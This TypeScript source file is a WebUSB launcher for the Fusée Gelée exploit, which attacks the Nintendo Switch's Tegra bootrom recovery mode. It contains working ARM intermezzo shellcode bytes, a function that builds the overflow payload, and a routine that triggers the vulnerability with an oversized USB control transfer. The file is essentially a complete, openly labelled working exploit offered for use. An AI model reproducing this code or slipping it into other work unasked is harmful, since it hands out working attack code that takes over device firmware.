/**
 * WebUSB Fusée Gelée launcher, ported from atlas44/web-fusee-launcher (MIT)
 * which itself ports ktemkin/fusee-launcher. Intermezzo + RCM smash are unchanged.
 */

/** NVIDIA (Switch RCM enumerates as APX). */
export const NVIDIA_VENDOR_ID = 0x0955;

const EXAMPLE_PAYLOAD_URL = "/switch/fusee.bin";

const INTERMEZZO = new Uint8Array([
  0x44, 0x00, 0x9f, 0xe5, 0x01, 0x11, 0xa0, 0xe3, 0x40, 0x20, 0x9f, 0xe5, 0x00, 0x20, 0x42, 0xe0,
  0x08, 0x00, 0x00, 0xeb, 0x01, 0x01, 0xa0, 0xe3, 0x10, 0xff, 0x2f, 0xe1, 0x00, 0x00, 0xa0, 0xe1,
  0x2c, 0x00, 0x9f, 0xe5, 0x2c, 0x10, 0x9f, 0xe5, 0x02, 0x28, 0xa0, 0xe3, 0x01, 0x00, 0x00, 0xeb,
  0x20, 0x00, 0x9f, 0xe5, 0x10, 0xff, 0x2f, 0xe1, 0x04, 0x30, 0x90, 0xe4, 0x04, 0x30, 0x81, 0xe4,
  0x04, 0x20, 0x52, 0xe2, 0xfb, 0xff, 0xff, 0x1a, 0x1e, 0xff, 0x2f, 0xe1, 0x20, 0xf0, 0x01, 0x40,
  0x5c, 0xf0, 0x01, 0x40, 0x00, 0x00, 0x02, 0x40, 0x00, 0x00, 0x01, 0x40,
]);

const RCM_PAYLOAD_ADDRESS = 0x40010000;
const INTERMEZZO_LOCATION = 0x4001f000;
const PACKET_SIZE = 0x1000;
const VULNERABILITY_LENGTH = 0x7000;

export type FuseeLog = (message: string) => void;

export function webUsbSupported(): boolean {
  return typeof navigator !== "undefined" && Boolean(navigator.usb);
}

export function createRCMPayload(intermezzo: Uint8Array, payload: Uint8Array): Uint8Array {
  const rcmLength = 0x30298;
  const intermezzoAddressRepeatCount = (INTERMEZZO_LOCATION - RCM_PAYLOAD_ADDRESS) / 4;
  const rcmPayloadSize =
    Math.ceil(
      (0x2a8 + 0x4 * intermezzoAddressRepeatCount + 0x1000 + payload.byteLength) / 0x1000,
    ) * 0x1000;

  const rcmPayload = new Uint8Array(rcmPayloadSize);
  const view = new DataView(rcmPayload.buffer);

  view.setUint32(0x0, rcmLength, true);
  for (let i = 0; i < intermezzoAddressRepeatCount; i++) {
    view.setUint32(0x2a8 + i * 4, INTERMEZZO_LOCATION, true);
  }

  rcmPayload.set(intermezzo, 0x2a8 + 0x4 * intermezzoAddressRepeatCount);
  rcmPayload.set(payload, 0x2a8 + 0x4 * intermezzoAddressRepeatCount + 0x1000);
  return rcmPayload;
}

export function bufferToHex(data: DataView): string {
  let result = "";
  for (let i = 0; i < data.byteLength; i++) {
    result += data.getUint8(i).toString(16).padStart(2, "0");
  }
  return result;
}

export async function writePackets(device: USBDevice, data: Uint8Array): Promise<number> {
  let remaining = data;
  let writeCount = 0;
  while (remaining.length) {
    const chunk = remaining.subarray(0, Math.min(remaining.length, PACKET_SIZE));
    remaining = remaining.subarray(chunk.length);
    const packet = new Uint8Array(chunk.length);
    packet.set(chunk);
    await device.transferOut(1, packet);
    writeCount += 1;
  }
  return writeCount;
}

export async function requestRcmDevice(): Promise<USBDevice> {
  const usb = navigator.usb;
  if (!usb) {
    throw new Error("WebUSB is not available in this browser.");
  }
  return usb.requestDevice({ filters: [{ vendorId: NVIDIA_VENDOR_ID }] });
}

export async function loadExamplePayload(): Promise<Uint8Array> {
  const res = await fetch(EXAMPLE_PAYLOAD_URL);
  if (!res.ok) {
    throw new Error(`Could not load example payload (${res.status}).`);
  }
  return new Uint8Array(await res.arrayBuffer());
}

export function readFileAsUint8Array(file: File): Promise<Uint8Array> {
  return new Promise((resolve, reject) => {
    const reader = new FileReader();
    reader.onload = () => {
      const result = reader.result;
      if (!(result instanceof ArrayBuffer)) {
        reject(new Error("Could not read payload file."));
        return;
      }
      resolve(new Uint8Array(result));
    };
    reader.onerror = () => reject(reader.error ?? new Error("Could not read payload file."));
    reader.readAsArrayBuffer(file);
  });
}

export async function launchPayload(
  device: USBDevice,
  payload: Uint8Array,
  log: FuseeLog,
): Promise<void> {
  await device.open();
  log(`Connected to ${device.manufacturerName} ${device.productName}`);

  await device.claimInterface(0);

  const deviceID = await device.transferIn(1, 16);
  if (!deviceID.data) {
    throw new Error("Switch did not return a device ID.");
  }
  log(`Device ID: ${bufferToHex(deviceID.data)}`);

  const rcmPayload = createRCMPayload(INTERMEZZO, payload);
  log("Sending payload...");
  const writeCount = await writePackets(device, rcmPayload);
  log("Payload sent!");

  if (writeCount % 2 !== 1) {
    log("Switching to higher buffer...");
    await device.transferOut(1, new ArrayBuffer(PACKET_SIZE));
  }

  log("Triggering vulnerability...");
  await device.controlTransferIn(
    {
      requestType: "standard",
      recipient: "interface",
      request: 0x00,
      value: 0x00,
      index: 0x00,
    },
    VULNERABILITY_LENGTH,
  );
}
